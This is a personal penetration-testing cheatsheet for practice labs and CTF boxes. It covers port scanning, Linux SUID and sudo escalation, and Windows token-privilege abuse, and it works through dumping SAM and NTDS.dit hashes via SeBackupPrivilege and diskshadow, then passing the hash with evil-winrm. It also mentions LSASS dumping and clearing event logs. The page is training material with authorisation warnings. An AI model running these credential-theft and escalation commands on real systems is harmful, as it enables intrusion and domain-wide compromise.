---
title: Cheatsheet
nav_order: 5
---

# Cheatsheet
{: .no_toc }

Commands I keep reaching for. Grows as I do more boxes.

<details open markdown="block">
<summary>Contents</summary>
{: .text-delta }
1. TOC
{:toc}
</details>

---

{: .warning }
> These are for machines you're authorised to test — practice labs, or systems you own. Nothing here belongs on a network you don't have permission to touch.

## Recon

```bash
export TARGET=192.168.x.x

# Full TCP port scan, then re-scan the open ports in depth
nmap -p- -sT -T4 -v --open $TARGET
nmap -p 21,61000 -sC -sV $TARGET
```

## FTP

```bash
ftp $TARGET            # try user "anonymous", blank password
# inside ftp: ls -la, then: get <file>
```

## SSH

```bash
chmod 600 id_rsa                       # SSH rejects a world-readable key
ssh -i id_rsa user@$TARGET -p <port>   # remember non-standard ports
```

## Linux privilege escalation

```bash
sudo -l                                   # what can I run as root?
find / -user root -perm /4000 2>/dev/null # SUID binaries
# look up anything unusual on https://gtfobins.github.io/
```

{: .tip }
> Whenever an unusual binary shows up as SUID or in `sudo -l`, check GTFOBins before anything else. It's the fastest path on a lot of easy and medium Linux boxes.

## Windows privilege escalation — abusing privileges

`whoami /priv` is the **first thing to run on any Windows foothold**. Service, IIS, SQL and backup accounts often look unprivileged but hold one token that is a direct road to SYSTEM. If a privilege is listed — even as *Disabled* — you can almost always enable it from your own session, so treat the whole list as live.

```powershell
whoami /priv
```

{: .warning }
> Authorised targets only — practice labs or systems you own. Dumping credential stores or loading drivers on anything else is a crime, not a cheatsheet entry.

### Every token that matters

| Privilege | What it grants | Road to SYSTEM |
|:----------|:---------------|:---------------|
| **SeImpersonatePrivilege** | Impersonate a client token | **Potato attacks** — PrintSpoofer, GodPotato, RoguePotato, JuicyPotatoNG (JuicyPotato pre-1809). The classic service-account escalation. |
| **SeAssignPrimaryTokenPrivilege** | Assign a primary token to a process | Same potato/token tooling as SeImpersonate |
| **SeDebugPrivilege** | Open *any* process | Dump LSASS (`procdump -ma lsass.exe`, mimikatz) for creds, or inject into / migrate to a SYSTEM process |
| **SeBackupPrivilege** | Read *any* file (ACL bypass) | Copy SAM/SYSTEM or NTDS.dit → secretsdump → pass-the-hash *(worked example below)* |
| **SeRestorePrivilege** | Write *any* file / registry key | Overwrite a service binary or a hijackable DLL, or set an `Image File Execution Options` debugger, then restart it as SYSTEM |
| **SeTakeOwnershipPrivilege** | Take ownership of any object | Own a SYSTEM-writable file (e.g. a service DLL, `utilman.exe`), grant yourself write, replace it |
| **SeLoadDriverPrivilege** | Load a kernel driver | Load a known-vulnerable signed driver (e.g. `Capcom.sys`) via `EoPLoadDriver` → kernel code exec |
| **SeManageVolumePrivilege** | Full volume access | `SeManageVolumeExploit` → write to `C:\` → DLL hijack → SYSTEM |
| **SeCreateTokenPrivilege** | Forge arbitrary tokens | Build a SYSTEM token directly (mimikatz / `NtCreateToken`) |
| **SeTcbPrivilege** | Act as part of the OS | Craft a token with LocalSystem group membership |
| **SeEnableDelegationPrivilege** | Mark accounts trusted for delegation (DC) | Kerberos delegation abuse across the domain |

{: .tip }
> If you see **SeImpersonatePrivilege** on a service account, reach for a Potato first — it's the single most common Windows privesc on CTF and real boxes. Full abuse recipes for every token are on [Priv2Admin](https://github.com/gtworek/Priv2Admin) and [HackTricks](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens.html); living-off-the-land binaries on [LOLBAS](https://lolbas-project.github.io/).

Lower-value tokens worth noting: **SeSecurityPrivilege** (read/clear the Security event log — covering tracks), and **SeShutdownPrivilege** / **SeRemoteShutdownPrivilege** (reboot, occasionally useful to trigger a DLL reload).

---

### Worked example: SeBackupPrivilege → domain hashes

`SeBackupPrivilege` lets an account read *any* file on the system, bypassing ACLs, so the OS can back it up. That read-anything power is enough to copy the files Windows normally keeps locked — the password hives — and crack or pass the hashes they contain.

**Enable the privilege** (upload the helper DLLs first, e.g. via `evil-winrm`'s `upload`):

```powershell
# On the target (PowerShell)
Import-Module .\SeBackupPrivilegeCmdLets.dll
Import-Module .\SeBackupPrivilegeUtils.dll

Set-SeBackupPrivilege      # turn it on for this session
Get-SeBackupPrivilege      # confirm it's enabled
```

### Method A — local SAM + SYSTEM (standalone / workstation)

```powershell
# Copy the locked hives out using the backup privilege
Copy-FileSeBackupPrivilege C:\Windows\System32\config\SAM    C:\Users\Public\SAM
Copy-FileSeBackupPrivilege C:\Windows\System32\config\SYSTEM C:\Users\Public\SYSTEM
```

```bash
# Pull them back (evil-winrm: download SAM / download SYSTEM), then on Kali:
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

That yields the local account hashes, including the local Administrator.

### Method B — NTDS.dit via diskshadow (domain controller)

On a DC the goods are in `NTDS.dit`, which is locked while AD is running. A Volume Shadow Copy gives you a readable snapshot to copy from.

```text
# shadow.txt (feed this to diskshadow)
set context persistent nowriters
add volume c: alias pwn
create
expose %pwn% z:
```

```powershell
diskshadow /s C:\Users\Public\shadow.txt       # mounts the snapshot as Z:

Copy-FileSeBackupPrivilege z:\Windows\NTDS\ntds.dit            C:\Users\Public\ntds.dit
Copy-FileSeBackupPrivilege z:\Windows\System32\config\SYSTEM   C:\Users\Public\SYSTEM
```

```bash
# Download both, then on Kali dump the whole domain's hashes:
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
```

### Pass-the-hash to a shell

No cracking needed — authenticate with the NTLM hash directly:

```bash
evil-winrm -u Administrator -H <NTLM_hash> -i <IP>
```

## Flags

```bash
cat local.txt   # user flag, usually in the home directory
cat proof.txt   # root flag (PG); HTB calls it root.txt
```
